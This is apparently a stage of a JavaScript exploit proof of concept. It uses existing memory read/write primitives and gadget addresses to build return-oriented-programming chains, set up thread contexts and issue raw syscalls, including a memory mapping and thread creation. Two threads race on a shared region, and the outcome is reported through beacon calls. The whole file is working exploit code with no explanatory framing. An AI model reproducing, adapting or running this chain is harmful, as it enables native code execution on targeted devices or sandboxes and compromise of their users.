function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}
function poc_call(address, args = []) {
  return { address: address, args: args };
}
function poc_run() {
  const targets = native_context.targets;
  const SHARED = 0x30000000 + 0x1000;
  const TS = 0x30000000 + 0x1800;  // not used yet; children park in-plan
  const ctxA = malloc(0x500);
  const ctxB = malloc(0x500);
  const tsA = malloc(16);
  const tsB = malloc(16);
  const stackA = malloc(0x200);
  const stackB = malloc(0x200);
  const proofA = malloc(8);
  const proofB = malloc(8);
  const tidA = malloc(8);
  const tidB = malloc(8);
  const tsP = malloc(16);
  for (let off = 0; off < 0x500; off += 8) {
    write64(ctxA + off, 0n);
    write64(ctxB + off, 0n);
  }
  write64(tsA, 0x7fffffffn); write64(tsA + 8, 0n);
  write64(tsB, 0x7fffffffn); write64(tsB + 8, 0n);
  write64(tsP, 1n); write64(tsP + 8, 0n);
  function childChain(stack, marker, shared, ts, proof) {
    const T = stack + 0x100;
    write64(T, targets.pop_rax);
    write64(T + 8, 27n);
    write64(T + 0x10, targets.pop_rdi);
    write64(T + 0x18, ts);
    write64(T + 0x20, targets.pop_rsi);
    write64(T + 0x28, 0n);
    write64(T + 0x30, targets.syscall_wrapper);
    write64(T + 0x38, targets.pop_rsp);
    write64(T + 0x40, T);
    return { T: T };
  }
  const cA = childChain(stackA, 0xAAAAAAAAAAAAAAAAn, SHARED, tsA, proofA);
  const cB = childChain(stackB, 0xBBBBBBBBBBBBBBBBn, SHARED, tsB, proofB);
  function armCtx(ctx, chainT, marker, shared) {
    write64(ctx + 0x108, 0x480n);
    write32(ctx + 0xd0, 0);
    write64(ctx + 0x110, 0x10000n);
    write64(ctx + 0xc0, 0x43n);
    write64(ctx + 0x100, 0x3bn);
    write64(ctx + 0xe0, targets.store_rax);
    write64(ctx + 0xf8, chainT);
    write64(ctx + 0x78, marker);
    write64(ctx + 0x48, shared);
  }
  armCtx(ctxA, cA.T, 0xAAAAAAAAAAAAn, SHARED);
  armCtx(ctxB, cB.T, 0xBBBBBBBBBBBBn, SHARED);
  write64(proofA, 0n);
  write64(proofB, 0n);
  const plan = [];
  plan.push(poc_syscall(0x1dd, [0x30000000, 0x200000, 0x33, 0x1002, 0xffffffff, 0]));
  plan.push(poc_syscall(430, [ctxA, tidA, 0]));
  plan.push(poc_syscall(430, [ctxB, tidB, 0]));
  plan.push(poc_syscall(27, [tsP, 0]));
  setTimeout(() => {
    try {
      const slot = (k) => BigInt(stage_view.getUint32(RESULT_OFF + k * 8 + 4, true)) * 4294967296n +
        BigInt(stage_view.getUint32(RESULT_OFF + k * 8, true));
      const map_ret = slot(1);
      const thrA = slot(2);
      const thrB = slot(3);
      let shared = '';
      try {
        shared = '0x' + read32(SHARED).toString(16);
      } catch (e) {
        shared = 'THROW';
      }
      beacon('RACE', 'map=0x' + map_ret.toString(16) +
        '|thrA=0x' + thrA.toString(16) + '|thrB=0x' + thrB.toString(16) +
        '|shared=' + shared +
        (shared === '0xaaaaaaaa' ? '|A-WON' : shared === '0xbbbbbbbb' ? '|B-WON' : ''));
      flush_beacons();
    } catch (e) {
      beacon('ERR_ERR', String(e));
      flush_beacons();
    }
  }, 2500);
  return plan;
}
